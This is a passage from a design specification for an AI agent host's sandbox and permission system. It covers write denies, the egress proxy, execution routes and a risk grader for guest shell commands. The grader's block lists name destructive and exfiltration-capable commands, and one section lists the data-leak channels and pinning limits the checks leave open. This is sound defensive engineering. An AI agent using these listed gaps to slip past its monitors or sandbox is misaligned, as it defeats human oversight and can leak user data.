submodule stores and configured hook paths. It holds the metadata of
every linked worktree and the shared controls. What Ave does not
recognize in `modules` or `worktrees` stays read-only. Root bindings are captured once and
retained grants use those canonical identities, so retargeting an alias cannot
grant another target. Actual grants preserve physical Unicode and POSIX backslash
spellings; matching normalization cannot grant or deny a different physical
sibling. A `.git` that cannot be read refuses the
command. A root whose route is not proven local loses its write grant. Containing
ancestor grants are also removed so they cannot reopen it; narrower roots keep
their grants. Required metadata denies remain explicit outside the roots
and above retained child grants. Additional discovered entries have a 32 KiB
serialized budget, excluding mandatory loader and application denies. POSIX
backends have a separate 64 KiB ceiling for the full write-deny array. This
reserves space for profile expansion, mount arguments, other rules and
environment within the conservative 256 KiB exec argument baseline. The
expanded macOS wrapper also has a 192 KiB launch ceiling. Policy assembly fails
closed with localized folder-narrowing guidance when a discovery or POSIX
assembly budget is exceeded.

On Windows, the native ACL helper reads session and worker stamps as JSON from
stdin through EOF. Each row carries a complete path. The host bounds the read
and write deny lists together to 1,024 rows and 256 KiB of UTF-8 JSON, including
the envelope. It checks admission before expansion and checks the expanded
request before writing stdin. The shared glob scan checks at most 16,384 visits
across matching and nonmatching entries. Narrow a configured glob that exhausts
that allowance. The session also checks the cumulative retained wrap denies
before adding more. An over-limit policy refuses the operation in full.
Per-exec deny deltas share the helper's command line with the shell command and
environment overlay. Before launch, the wrapper checks the fully quoted line,
including the terminating NUL, against the 32,767 UTF-16-unit limit. Container
requests are checked separately as a whole and use an
authenticated pipe when they exceed the inline argument budget.
When preparation withholds write access, the existing tool result and terminal
output name each withheld root before a later filesystem permission error.
On macOS, case-insensitive backend patterns additionally protect nested Git
controls at any depth, including future entries. Typed exact-entry Seatbelt
rules protect marker creation and regular pointer-file writes without denying
an existing directory's children, and keep the parent folders of Git control
files in place.
Linux uses `.git/HEAD` to classify repository
and non-repository roots, and also protects controls in a partial `.git`
directory without `HEAD`. It uses literal controls of the write root's own
repository, read on each command. Project size does not affect write access.

Native control-write, repository-metadata and socket regression tests require
working isolation on macOS and Linux, with ordinary write or connection
positive controls. Missing dependencies or failed initialization fail those
tests. Windows skips explicitly. Local runs may explicitly opt out with
`AVE_SKIP_NATIVE_SANDBOX_TESTS=1`; CI does not honor that opt-out. Generated
wrapper arguments alone do not establish native enforcement.

#### Reads, network and status

Reads remain broad. This policy adds no sandbox read denies and preserves
existing read protections, including the [saved-session projection](#saved-session-reads).
The host sensitive-path floor and other mandatory host gates retain authority
even for a sandboxed command.

**Installed Node, Bun and Python on Windows.** The container of an isolated
PowerShell command reads only what its list names, so each start finds the
three on PATH and adds their install folders to its reads, never to its writes.
[contained-path-runtime.ts](../../src/sandbox/contained-path-runtime.ts) checks
each folder with the rules it applies to a local extension's program: it is on
a fixed disk, is not a profile or drive root, holds and sits in no protected or
Ave path, and no project, saved write folder or temp folder overlaps it. The
shell adds the Downloads folder and the user's temp folder to that list. An app
execution alias is no install. The folder must be the program's own: npm sits
beside `node.exe`, `Lib` beside `python.exe`, and Bun is in its own `.bun\bin`,
`BUN_INSTALL\bin` or release folder. A shared folder of shims, a virtual
environment and a Conda base install, which holds every environment made from
it, are not opened. PATH entries that lead to a network share are not looked into.

An unattended shell, of a workflow stage or of a job from the owner's own other
computer, gets the same install folders with the same settings files closed.
They re-open nothing else in the home folder that is closed to it.

These folders bring the one read deny this section adds: settings files that
can hold a sign-in (`npmrc`, `bunfig.toml`, `pip.ini` and the like) are denied
inside an opened folder when they exist. The user's read denies hold there too.
The container takes paths, not patterns, so Ave looks up which existing files
in the folder a pattern names and denies those; the folder stays open. That
lookup runs once per start and is apart from the 20,000 entries that patterns
may walk in all other read roots together, past which a start is refused: a
Python install alone holds more. The whole folder stays closed when

- a read deny names it or a folder above it, or one path in it that is absent;
- the names of the matching files pass 256 KiB, a quarter of what one container
  request holds, or the folder holds more than 100,000 entries;
- a pattern has a character class or a short name that may match in it;
- it cannot be checked, or one of its settings files is a link.

The shell then starts as it does without the folder. The parser and a variable
read that Ave scans before it runs never get these folders. When a command
fails because one of the three could not be started, its result says that the
program is installed, names the read rule when one keeps it closed, and says
not to install it again.

On every system an isolated shell sets `npm_config_update_notifier=false`,
or hands on the value the person set, so `npm test` does not ask for a network
connection to look for a newer npm. `npm install` still asks.

Sandboxed shell network traffic must pass through the local egress proxy.
The shell domain allowlist starts empty; plugin-declared domains do not seed
it. An unknown destination invokes the host approval callback and the existing
approval dock, offering allow once, always for this destination, or deny when
the destination can hold a persistent grant. Allow once covers that host and
port for the current shell invocation. The card is shown before the name is looked
up, and says that an address may stay unchecked when only an upstream proxy can
look it up; allow once then covers that one connection and leaves no grant. A
name that turns out to be local or private asks again. Always persists the destination through the
[egress grant store](../../src/permissions/egress-grants.ts), so later matching
requests can proceed without another ask. Grants retain the destination's
network class and shell origin; they do not authorize plugin or terminal
traffic. Persistent scopes require verified public destinations and sufficient
invocation attribution. Local or private-network and unverified destinations
offer only allow once or deny, except that an address of this computer or the
home network which the person wrote needs no answer (decision tree, "Addresses
the person wrote"); reserved destinations remain denied. The store
retains other scopes for its existing consumers, but builtin shell prompts
offer only once and always.
Deny, approval failure and timeout return a clear network access error to the
command without opening egress.
Headless and auto-mode requests use the same configured permission reviewer
and escalation path as other asks. Direct sockets cannot bypass the proxy.
Unix-domain sockets are denied for shell commands by default; plugin worker
control channels do not grant shell access to those sockets.

When shell confinement is inactive because the setting is off, the runtime is
unavailable or the platform is unsupported, the chat header and Settings show
a persistent, non-dismissable sandbox-off status and localized reason. The
status reports effective shell confinement, including a platform that can
confine plugins but cannot confine shell commands. Session approval does not
change sandbox activation for later commands.

### Route-neutral execution foundation

Shell authorization and execution location are separate decisions. The
route-neutral contract in
[execution-router.ts](../../src/permissions/execution-router.ts) defines three
possible substrates:

| Route | Intended boundary | Current availability |
| --- | --- | --- |
| `workspace-sandbox` | OS-enforced workspace-scoped shell | Mapped from a verified workspace shell plan. |
| `disposable-container` | Disposable Linux guest | Available through either strict same-process operator attestation or the host-native workload broker. These are distinct authorities. |
| `host` | Current-user host shell | Mapped from a legacy plain-shell plan. Existing approval rules remain authoritative. |

The Host hashes the normalized request into an immutable `EffectEnvelope`,
issues a generation-bound `ExecutionCapability`, and produces an immutable
`ExecutionPlan` with the chosen route, decision and fallback. Raw command text
does not enter the route projection. Stable identities cover the effect digest,
cwd, unresolved requirements, runtime limits, capability generation and final
decision, so a changed request or capability generation cannot reuse the same
identity. Structural lookalikes are not host-issued capabilities, plans or
grants.

`workspace-sandbox` requires the issued legacy plan to declare both filesystem
and process confinement as `true`; an omitted legacy `confines` field is not
treated as full confinement by the route-neutral layer. The capability
generation is captured with the legacy plan at issuance and must match the
route capability. A later sandbox generation cannot be paired with that stale
plan, and a grant cannot be issued after its generation becomes stale.

The legacy `HostShellExecutionPlan` still supplies workspace-sandbox and
plain-child mechanics. Without a workload broker, the router orders a full
workspace sandbox first, a live operator-attested disposable guest second, and
an unconfined host last. An active workload broker is exclusive: it advertises
only `disposable-container`, so a broker outage or rejected capability cannot
become local execution.

After normal authorization, each disposable invocation receives an immutable
one-shot `ExecutionGrant`. A shell grant binds the final command, resolved cwd,
runtime limits, legacy plan and capability generations. A canonical-file grant
binds the exact host-created tool instance, schema-normalized input, guest cwd,
broker identity and generation. The consumer checks object identity, route,
effect digest and current generations, then consumes the grant once. Missing,
forged, replayed, mismatched, expired or stale grants fail closed. Audit metadata
records the chosen route and a public-safe capability projection.

Shell path results distinguish a hard policy boundary from an
`analysis-uncertain` requirement. An uncertain default request may not select
the host route automatically. The same-process operator-attested route can
satisfy dynamic, recursive and guest path-boundary uncertainty, but it retains
the host shell grammar, structural and sensitive-path checks before spawning in
that already-confined process.

#### Recursive PowerShell traversal

Two classifiers answer different questions about PowerShell traversal:

- **Definite** ([powershell-recursive-traversal.ts](../../src/shared/powershell-recursive-traversal.ts)):
  the command certainly walks a tree. It covers:
  - a `-Recurse` or `-Depth` name prefix on a filesystem cmdlet that takes one.
    A colon-bound dynamic value counts as enabled; only a literal false does
    not;
  - Get-ChildItem's `-s`;
  - the robocopy/xcopy/findstr recursive switches;
  - archive creation that reads an operand tree (below).

  Measured runtime binding in PowerShell 5.1 and 7 resolves `gci -d 1 src` to Depth, while `-ad` and `-Directory` remain flat directory filters.
  The filesystem cmdlets with recursion parameters are Copy-Item and Remove-Item
  (`-Recurse`), and Get-ChildItem (`-Recurse`, `-Depth`). Prefixes bind against
  that cmdlet's parameters, with declared parameters taking precedence over
  common and provider parameters; an ambiguous prefix alone is not traversal.
  Native recursive switches include findstr's `/s` (bundled, as in `/si` or
  `/s/offline`, or dash-prefixed),
  xcopy's `/s`, `/e`, `/t` (slash prefixes only; a bundle such as `/s/m` or
  `/se` counts whatever its other letters; the named `/exclude`, `/compress`,
  `/[-]sparse` and `/noclone` do not), and
  robocopy's `/s`, `/e`, `/mir` (also dash-prefixed, without bundles). A colon
  starts an option's value (`/exclude:C:/x.txt`, `/c:a/s`), which is not read
  as switches. Since a dynamic argument to these commands may carry a switch,
  and so may the verbatim text after `--%` (which expands `%VAR%` at run
  time), the may-traverse check keeps the forced ask for both.

  The host PowerShell block (`validatePowerShellAst`, including the Remove-Item
  recursive-and-forced check) and the permission decision both import it.
- **May** (`mayTraversePowerShellRecursively`): a fail-closed superset.
  Unknown, launcher and dynamic command names, archivers whose mode or operand
  is undecidable, unresolved Get-ChildItem operands and unparsed input count as
  walking. Only the permission decision
  uses it, and only on the MXC route, where it keeps the forced modal ask for
  the undecidable remainder. It is never a host-block rule.

Archivers are classified by mode, because listing or extracting an archive does
not walk an existing tree:

| Class | Forms | Result |
|---|---|---|
| Definite | tar create, append or update: `c`/`r`/`u` in a bundled first argument (`tar cf`) or a dash bundle (`-czf`), or `--create`/`--append`/`--update` and unique long-option prefixes of any length (`--cr`, `--ap`, `--up`), skipping the value word of an option that takes one (`--file -t -c`, `-f -t -c`); 7z, 7za or 7zr `a`/`u`; `zip -r` (also bundled, as in `-qr`, and `--recurse-paths`); Compress-Archive whose `-Path` (by prefix or position) is a wildcard, or whose `-Path`/`-LiteralPath` is directory-shaped (`.`, `..`, or a trailing separator) | denied on both layers |
| Not traversal | tar `-t`/`-x`, 7z `l`/`x`/`e`/`t`, unzip, Expand-Archive | not a traversal; extraction writes belong to the write policy |
| Undecidable | a tar long option that is ambiguous or unknown to the GNU option table, when no later static mode decides (Windows ships bsdtar, whose options differ; a word after such an option may be its value, so only a create mode then decides); every 7z command other than `a`/`u`/`l`/`x`/`e`/`t`; a mode that is not static: a dynamic first argument, bundled flags from a variable or splat, a dynamic 7z command, zip with a dynamic argument and no `-r`; Compress-Archive with a dynamic path, a path from the pipeline, or a literal non-wildcard path not shaped as a directory | not definite, so the host does not refuse it; `may`, so MXC keeps the forced ask |

A literal Compress-Archive path such as `src` may be a file or a directory.
The shared classifier reads no filesystem state, so both layers see the same
answer: undecidable, not denied.

Definite recursion is refused on container-backed shell routes, the pinned or
explicitly approved host shell, and the Windows plain child. The only exception
is the disposable container, whose grant relaxes `dynamic-path`. The reason is
that the host block is the final layer before spawn. The MXC link-traversal
measurement (T6) covered only non-recursive reads through links inside MXC. The
permission decision therefore denies definite recursion up front, at layer 0
with the host block's exact refusal text, wherever the selected route does not
relax `dynamic-path`. A user never sees an ask that execution then refuses.

Enabling recursive PowerShell on MXC later would need two things. First, a
container-layer measurement of the recursive forms through junctions and
directory links. Second, a deliberate change to the host block. The decision
follows the shared classifier and the route fact, so it needs no separate edit.

The route fact is one value. `executionPlanPathPolicyRelaxations(plan)` derives
the relaxations a grant for the selected plan would carry. The executor passes
that value for the plan it selected before authorization as
`shellExecution.pathPolicyRelaxations`; an absent value means none. Grant
issuance recomputes it from the final, possibly rebuilt plan. If it differs
from what the decision saw, issuance refuses with an internal-contract error,
so nothing runs under a decision made for another route. Consumption compares
the grant's relaxations with the same function and fails closed on a mismatch.
A rebuild from host to `analysis-required` keeps the empty set and is
unaffected.
Every route other than a disposable container (host, workspace sandbox,
approval-required) is also re-observed at the final handler boundary, so a
newly available disposable route cannot reuse that decision's empty relaxations.

The host-native broker route has a different boundary. The controller cannot
open the workload filesystem directly, and the workload is created without
host binds, devices, Compose secrets/configs, added Linux capabilities or
controller environment. The executor therefore does not canonicalize guest
paths against the host filesystem and does not run the host Bash structural
parser on a command that the broker executes inside the guest. Guest paths are
normalized with POSIX semantics against the capability-bound guest cwd or HOME.
Normal tool authorization, reviewer policy, audit, request bounds and deadlines
remain mandatory. PowerShell has no broker backend and fails closed.

The reviewer grades a routed invocation against the substrate its effects land
on. When the executor selects `disposable-container` for a shell **through the
workload broker**, or the brokered canonical route for a file tool, it records
that host-derived `DisposableSubstrate` on the invocation's permission context
(assigned on every invocation, so a value inherited on a caller's context never
survives onto a host-routed call), and
[sandbox-capability.ts](../../src/permissions/sandbox-capability.ts) resolves
the reviewer capability to `disposable-container` (verified; filesystem and
process confined, network not claimed) ahead of the host-shell plan, whose
`none` describes a plain child that call never spawns. The rule classifier
then grades guest-scoped effects as such. A read or write of any guest path
is LOW. A guest shell is graded first match wins:

1. **Destructive → MEDIUM** (risk evidence for the permission pipeline;
   critical deletion remains a forced floor). Matched on raw text and on tokens, so quoted command
   names, long options and `--` count; a dangerous long option matches when
   its spelling is a prefix of the dangerous name, the way GNU and git resolve
   abbreviations. This covers `rm`/`unlink`/`shred`/`truncate`/`dd`,
   `find -delete`, `git clean`, `git reset --hard`, `git checkout -- <path>`
   and `git checkout .`, `git restore` without `--staged`, `git stash
   drop`/`clear`, rsync `--del*`/`--remove-source-files`, tar
   `--remove-files`, git ref deletion and forced ref overwrite (`git branch
   -d`/`-D`/`--delete`/`-f`/`-M`/`-C`, `git tag -d`/`--delete`/`-f`, `git
   checkout -B`, `git switch -C`, `git fetch --prune`/`--prune-tags`/`--force`,
   a forced refspec with a destination on `git fetch`/`git pull`
   (`+main:main`; a bare `+main` only updates remote-tracking refs, which the
   default refspec already forces), `git remote remove`/`prune`, `git mv -f`),
   `git checkout <tree-ish> <path>…` (two or more operands; a single operand,
   `git checkout f.txt`, cannot be told from a branch switch on the line and
   stays LOW — a stated limit), abandoning an in-progress merge,
   rebase or pick (`--abort`, `--skip`, `--quit`), the deleting git forms
   that are not on the allowlist at all (`git gc`, `git prune`, `git reflog
   expire`/`delete`, `git worktree remove`/`prune`, `git notes
   remove`/`prune`, `git update-ref -d`, `git symbolic-ref -d`, `git push
   --delete`/`--force`/`:ref`/`+ref`), and inline interpreter code (`python -c`, `node -e`,
   `perl -e`, `ruby -e`, `php -r`, a program read from stdin or a `data:`
   URL), whose effects cannot be graded from the line. Only deletion and
   discard verbs are destructive: a content edit, including emptying a file
   through a redirect (`> f`), `cp /dev/null f` or an editor (`sed -i d f`),
   is a plain edit and is not graded as destructive in the guest. History
   rewrites the reflog can recover (`git reset` without `--hard`, `git commit
   --amend`, `git rebase`) stay LOW; `git branch -f`/`-D` are destructive
   because they can drop an unmerged ref the reflog of `HEAD` never held.
   Removing regenerable state stays LOW too: build outputs and packages
   (`cargo clean`, `mvn clean`, `npm prune`, `apt-get purge`/`autoremove`)
   and `rmdir`, which only removes an empty directory, are not user work.
   This grade says nothing about which folder is deleted: a `find -delete`
   started at the project folder is a critical deletion, unless its tests of a
   name or a path leave every protected file and some other file out. Then it
   deletes files in that folder, like `rm` with their names (2027-01-02).
2. **Not on the guest allowlist → MEDIUM**, because the guest does not
   confine network. A leaf's argv and supported command structure must be
   visible on the line, subject to the script and planted-file limits below:
   any `$` expansion or backtick, any `NAME=value`
   environment assignment (including through `env`), `xargs`, or a
   `/dev/tcp`/`/dev/udp` path makes it ineligible. An eligible leaf must then
   match its tool's argv spec exactly: every option an exact allowlisted
   spelling for that tool and subcommand (so an abbreviation or an unknown
   letter in a short cluster fails, and no option value may carry a URL or a
   remote `host:path` — a `:` before any `/` — since tar, rsync and cp-like
   tools open a connection for that form: `tar -cf host:/a.tar` stays MEDIUM,
   and so does the same value after `--force-local`, which is admitted only
   for local archives. Options whose value is text rather than a file — a
   commit message, a format, a pattern, a date — are declared per tool and keep
   only the URL check, so `git commit -m "fix: x"` stays LOW. Toolchain
   flags passed through to another tool are parsed into their own words: go
   `-ldflags` admits only `-s`, `-w`, `-X name=value`, `-buildid=`,
   `-linkmode=internal` and similar, and `-gcflags`/`-asmflags` only
   optimisation, diagnostic, define and include flags, so `-extld`,
   `-extldflags`, `-linkmode=external`, `-importcfg` or any unknown tool
   flag is not LOW; a cargo `--target` must be a triple-shaped name, never a
   `.json` target spec path that can name the linker (a name that is not
   built in resolves through rustc's target search, so a planted target file
   is the planted-file limit); `rustc -C`, `cargo rustc` and
   `RUSTFLAGS` are not allowlisted), and
   every positional the tool's predicate — a bare package spec for installs
   (no URL, VCS or `@`-URL form, no source, registry, index or config
   option; a local path only as an editable target, `-e .`, or a requirement
   or constraint file, `-r requirements.txt`), a local path word (path
   characters only, so never a command string or a `host:path`), a literal
   git clone/fetch source (including the scp form `git@host:repo.git`), or for
   `curl`/`wget` a plain public URL with exact GET-only options. Wrappers that
   run another program (`uv run`, `bundle exec`, `bun run`, `bun x`, `npx`,
   `pnpm exec`, `yarn dlx`, …) grade the wrapped argv as a command of its own.
   `bun run <name>` is graded this way by design: bun resolves the same word
   to a package script, a file or a binary, and the line cannot tell which, so
   a script name that is not itself an allowlisted command (`bun run build`)
   stays MEDIUM, unlike `npm run <script>`. A name that coincides with an
   allowlisted command (`bun run test`, `bun run tsc`) grades as that command
   and is LOW; the script it may run instead is the same stated limit as
   `npm run <script>` below.
   A tool whose first positional is a subcommand names the allowed words
   explicitly (`git submodule update|init|status|sync`, never `foreach`), and
   options that name a program to run (`sort --compress-program`, `split
   --filter`, `install --strip-program`, `rg --pre`, `fd --exec`, `ag
   --pager`) are refused even on verbs that are otherwise local. That
   program-option guard is the host's own: the host read-only classification
   (`host-risk-inspector.ts`) uses the same check, so on the host too a
   read-only verb handed a program (`sort --compress-program` and its
   abbreviations, `ag --pager`, `rg --pre`/`--hostname-bin`, `fd --exec`/`-x`)
   is an execution, not a read. The host also resolves GNU getopt
   abbreviations of write flags (`sed --in-pl`, `sort --out`), treats
   `GIT_CONFIG_PARAMETERS` as an execution-selecting environment variable, and
   does not read `git reflog expire`/`delete` as an inspection: they rewrite
   the reflog.
   Everything else — any shell binary, `exec`, `eval`, `builtin`,
   `source`/`.`, BusyBox, aliases, a pipe or here-doc into a shell, unknown
   verbs, a path-qualified program outside the system bin directories, input
   the tokenizer cannot parse — stays MEDIUM.
3. **Otherwise LOW.**

**This does not detect every way data can leave the guest.** These channels
are not inspected and rely on the guest's own egress policy:

- The literal URL path, hostname and DNS lookup of an allowed download or
  clone are themselves a channel; a plain public URL is not proof that
  nothing is carried.
- Script files run by an allowlisted interpreter (`python3 x.py`,
  `node x.js`), and build, test and package tools that run project or package
  code (`make` including `make --eval` and `make SHELL=`, `npm run <script>`,
  `pytest -p`, install and build scripts, git hooks), and programs run from
  a module reference (`go run <module>@latest`).
- awk's `/inet/tcp` special files.
- Files an earlier guest write planted: config files (`.curlrc`, `.wgetrc`,
  `pip.conf`, `.npmrc`, `.git/config`) and requirement or constraint files
  (`pip install -r requirements.txt` reads `--index-url` and URL lines from
  the file).
- `git ext::` transports in a clone source are refused here and are also
  blocked by git's default `protocol.ext.allow`.

A listening server such as `python -m http.server` is inbound only and is not
egress.

Network-category tools are graded by the network rules exactly as on the
host. The
operator-attested container never becomes a substrate: it is same-process, the
shell is a plain child of the controller sharing its `~/.ave`, pid namespace
and environment, so that route keeps the host-shell plan grading. Approval
requests for a broker-routed shell carry the guest capability rather than the
host plan of a child that never spawns. The verdict
cache keys by the guest identity, so a host verdict never serves a guest call
and vice versa. An unverified or partially confined guest earns no relaxation.

The Docker broker independently binds and revalidates the exact container cgroup's
`memory.events` for OOM evidence.

Execution location, configuration, authentication and OS identity are separate
properties. A contained shell on macOS or Linux launches with a temporary HOME
and configuration profile for each invocation. It does not inherit the user's
terminal login state. Plain execution uses the host HOME and filtered child
environment. Both run as the current OS user; selecting host execution grants
no administrator privileges. The final host-owned execution plan determines
confinement; a temporary HOME alone is not an OS sandbox.

Bash and PowerShell accept `executionMode: "default" | "host"` and an optional
`justification`. Omission keeps the default route. An explicit host request
requires a nonblank justification and foreground execution. The host selects
the final plan after input hooks and before environment capture and path
analysis. Outside an operator-attested guest, host mode selects plain execution without
OS confinement. The ordinary host policy also covers the setting-off route.
Admission, deny and ask rules, credential restrictions, directory checks and
forced floors keep the order specified in the decision tree.
For an attended command, the ordinary rules and mode apply. A verified local
read may run without a card or review when native proof binds the final argv,
physical cwd, executable, owned environment and admitted local inputs.
A native proof miss uses the ordinary mode. A host command that needs an
explicit host card uses its verified desktop recipient and displays the command,
cwd and justification.

A command with no live approver needs an applicable saved user or project
allow rule, evaluated by the same matcher used for attended requests. It can
match an exact or a prefix rule where that recipe supports reuse. Conversation
and run grants, remembered approvals, read proof, Auto review and mode supply no
authority for this decision, except everyday Git work, Git reads and a new
repository in Allow mode with isolation off (see "Git work in Allow mode without
a person" in the decision tree). A scheduled template stage or descendant, a
headless user-owned surface or a forced floor retains its earlier denial.

The headless permit is one-use and carries the saved rule decision for the
exact command, dialect, resolved cwd and host plan. It binds the current user
and project policy versions, the manager's policy epoch and the physical cwd
identity. The launch handoff checks the binding again. Attended explicit
approval and other authorized host decisions use the same permit boundary.
Authenticated, session-bound remote users retain live admission and recipient
checks. A change to the command, cwd, plan, policy, or authority refuses the
launch and requires a fresh decision.

Persisted policy mutations in this host and the final execution grant share a
serial queue: a queued deny is durable before validation can grant the waiting
child. Final validation and the grant run synchronously. Uncoordinated external
edits that land after final validation are honoured from the next command.

Permit-bearing shells spawn with the bound physical realpath. On macOS and
Linux, a host-authored prelude checks the child's physical cwd and device/inode
before the user command, then waits for the host's final policy grant on a
private pipe. The prelude reports guard failure through that pipe and closes it
before user code runs. The host maps guard failure to the revocation error;
ordinary command output and exit status, including 197, remain intact. Native
Windows children reopen their cwd by path and get no child-side check. Instead,
a permit-bearing Windows Bash or PowerShell launch, on every route (plain host,
background, Windows sandbox and container wrappers), holds the approved
directory and every ancestor open without delete sharing, from before the final
check until the run's verdict. A helper process owns those handles and the only
handle to a kill-on-close job. The job launcher is always the host's direct
child. The binding rests on a private channel the host relays between the two
processes it started. The host checks that the first request names its
launcher's PID. The helper admits that process to its job after the process
signals an event duplicated into it. The launcher then runs the command in its own
nested job. A helper that is gone refuses the launch before the command runs,
and a helper that exits stops the whole tree through the OS. Neither job
allows breakaway, so a wrapper (sandbox runner or container) and its payload
stay in the job. The verdict comes only from the launcher, which runs inside
the hold job and so sees both a lost pin and the reap. When the root exits or
the host asks it to stop, it terminates its job, proves it empty, asks the
helper to recheck the held chain (the leaf reopened without following links
must keep its file id and not be a reparse point), writes one record on a
private handle and exits: `ok` with the command's exit code, `lost` (exit 125)
when the hold was refused or the directory changed, or `unconfirmed` (exit
125). The launcher bounds its own admission and teardown at 10 seconds each.
The host publishes a held run's result only after the launcher has exited and
reports exactly that record when it matches the exit code. Everything else
(a spawn error, a route error, a missing or garbled record, a launcher that
went with the job or never exits) is the single fail-closed result
`cwd-pin-unconfirmed`; it is never reported as reaped and never as the
command's code. Cancellation, timeout, background stop and session teardown ask
the launcher to stop by closing its input. Application quit does so for every
held launcher. Foreground and background launchers are registered when bound
and remain owned until exit is observed or the process is known to have never
started. A 15-second deadline starts at the stop request.
When it expires, the host closes the helper, the OS stops the tree, and the
result is `cwd-pin-unconfirmed`. Conversation deletion waits at most 15 seconds
for shell cleanup and returns `shell-cleanup-unproven` while launcher exit is
unproven. The conversation is kept and deletion can be retried after exit.
If app shutdown cuts the wait short, it records
pending runs as unconfirmed before the generic child kill. A lost
or unconfirmed verdict fails the run with a trusted `cwd-pin-lost` or
`cwd-pin-unconfirmed` reason carried outside the output (even after exit code
0; it is not cut by output truncation, and an interrupted call keeps it after
its own detail cut), and a command's own exit 125 stays its own. A background
run keeps its verdict until a read or stop has delivered it. A refused pinned
start fails the run and is never retried unpinned.
Descendants still running when the root exits are stopped, and the result says
so. Terminal tabs and launches without a permit are not held, and their
processes in a held directory keep running. The host also refuses before
spawn when the hold cannot be taken, no longer matches the approved identity,
or has been observed lost. While held, rename, delete and share-checked opens
that omit read sharing can be refused on the leaf and its ancestors. The plain
route has a same-user handle duplication residual in the pins-only class. A
same-user command can duplicate the event or verdict handle out of the launcher.
Container payloads are denied access to the launcher process. With pins only
and no child-side proof, a held leaf whose contents can be
removed can still become a junction in place and be restored before the reap
check; processes started through a system service (for example a scheduled
task or WMI) are outside the job. On the plain
host routes, final policy validation and native spawn share the same serial
queue. The sandbox and container routes run their own synchronous identity and
hold checks immediately before spawn.

On macOS and Linux, a background Bash block uses the same issued selection and
start approval as a foreground block. Moving an eligible running block to the
background transfers its lifetime without spawning again. Subsequent policy or
route changes apply to future commands. The invocation proxy evaluates each
connection under current egress policy, with approval delivery scoped to the
owning conversation. A one-use launch permit remains foreground-only.

A sandbox requested but unavailable carries `fallbackReason: "requested-sandbox-unavailable"`
and `sandboxed: false` in its host execution plan. The card, model environment
and tool result disclose the missing isolation. Explicit environment activation
failures retain the startup refusal described above. Every shell and hook
command on this plan takes the `sandbox-unavailable` forced ask on every OS:
the person approves it once or waives this sandbox ask for the conversation,
after which rules and mode decide later shells without a reviewer, and an
ordinary ask keeps this card; nothing is
saved; saved prefix rules, allow mode and auto review do not stand in for the
answer; a headless run denies. One saved rule passes the ask (owner decision
2026-11-25): a saved user or project rule that is exactly the command, when the
missing backend is the only forced reason for that command and boot verified
Ave home privacy. The pass saves nothing, holds no grant, and its audit reason
names the rule. With home privacy unverified or unpublished at boot, or with a
second forced reason, the command asks as before. Deny rules and the other protected floors keep their
place in the decision order, and host credential-store admission denial remains
authoritative. Such a shell spawns only on the one-shot permit minted from that
answer; `run_in_background` runs it in the foreground and a timeout does not
move it to the background. An explicit `executionMode: "host"` request on such
a host takes the same forced ask, and the conversation's waiver covers it; with
a backend ready it keeps the host-shell mode/human path. Plan
issuance, approval and execution permits must describe the same exact route.

#### Hosts with no usable sandbox backend

A host is on the unavailable plan when the sandbox is turned on and its start
fails or its requirements are not met. The requirements per OS:

| OS | Needed for a sandbox backend | Notice hint |
|---|---|---|
| Windows | The launcher reports the base container tier, the request validates and the start check passes. With containers unavailable, eligible commands require host approval. | none |
| macOS | The profile-backed container route requires macOS 15 or later on arm64 and a successful runtime check. | none |
| Linux | The bubblewrap container route needs working unprivileged user and network namespaces, a verified seccomp helper and a successful runtime check. | names a missing dependency |

The notice on the card and in the model environment says the sandbox is
unavailable and, where a missing package is the cause, what to install; the
sandbox returns after the install and a restart.

Inside a live operator-attested disposable one-shot, `executionMode: "host"`
means the strongest shell authority reachable by that process, which is still
the disposable guest. The router therefore selects `disposable-container` and
does not present or require an approval for an unconfined host it cannot reach.
If reacquisition fails or the capability changes before grant issuance, the
invocation fails closed instead of degrading to a plain host child.

Every plain-shell call requiring one-shot consent exposes its complete command
and resolved working directory before the decision. If sensitive-data masking
would change its arguments or working directory, the gate rejects the request
before parking it. Masking is retained; hidden command bytes cannot receive an
execution permit through a redacted display.

Host execution is not a credential broker. Programs may consult host
configuration, but the environment filter does not forward token variables or
the SSH agent, and authentication success is not guaranteed. Without OS
confinement, this feature cannot guarantee that arbitrary programs never read
credential files. The actual environment remains owned by
[safe-env.ts](../../src/tools/safe-env.ts) and the prepared invocation.
[shell-execution-environment.ts](../../src/shared/shell-execution-environment.ts)
provides shared descriptions for the system prompt and approval UI; the prompt
describes the default route, while the approval describes the final call's plan.

## Shared Browser Control And Effects

Browser sandboxing and context isolation apply in every control mode. Agent
origin consent and site capability consent are separate from that baseline and
from each other. Origin approval is not a complete browser network firewall.
The [architecture](architecture.md#browser-and-terminal-workspace) owns state,
tab lifetimes, and presentation; this section owns effect authorization.

### Agent-opened site consent

The [decision tree](permission-decision-tree.md) records the owner decision of
2026-11-08: builtin browser tool use is allowed in agent-opened tabs, while
loading a new origin requires this-site or any-site session consent. Site
grants never persist or pass to children. The host checks each top-level
document request before dispatch, including redirect and input-driven loads.
The navigation admission module alone may enable document-request interception,
continue an unchanged admitted request, or abort a refused request. It does not
read response bodies or rewrite request headers, methods or bodies. Agent
popups use the same site gate; body-bearing popups are refused rather than
converted to another request. User takeover and lease loss invalidate pending
loads. Popup admission and opening remain within the originating command's
exact guest and control lease; the command awaits their outcome and reports
opening failures. Document transitions under that same lease preserve consent,
while command failure or authority loss aborts pending consent before grants
can be recorded. An adapter signal cannot extend the command's lease lifetime.
Sensitive input, irreversible-submit guards, explicit rules and human
exfiltration consent remain in force.

One site grant covers opening and fetching (owner decision 2026-12-11, "fetch 는
두개를 묶도록하자. 그게맞겠다"). A this-site answer on the site card lets
`web_fetch` in the same conversation reach that exact origin at node R, the
remembered-approval step, after rules, floors and the exfiltration and egress
screens. A `web_fetch` conversation allow remembered by origin lets the agent
browser open that origin. Any-site stays browser-only, allow-once grants
nothing, and revoking the site in the browser ends both. Redirects, private
network targets and headless requests keep their own checks.

### User-owned surface choices

The [decision tree's resolved browser and host-terminal contracts](permission-decision-tree.md#network-browser-and-apps) govern user-owned browser tabs and the user's host terminal. Being a user-owned surface does not itself create a forced one-shot floor. The first eligible agent action offers one shared card:

- **Allow all this session** permits later eligible browser and host terminal actions without another ordinary card.
- **Auto** checks only logical consistency: does this action follow from the user's request and current task step, and target the intended tab/page or command without unrequested extras? Failure, error, missing intent or uncertainty uses a normal approval card. This is not a general risk assessment and does not reuse the general risk cache.
- **Ask every time** explicitly confirms this action and continues asking later. This is the default when no choice exists. Dismissing the card does not execute the action.

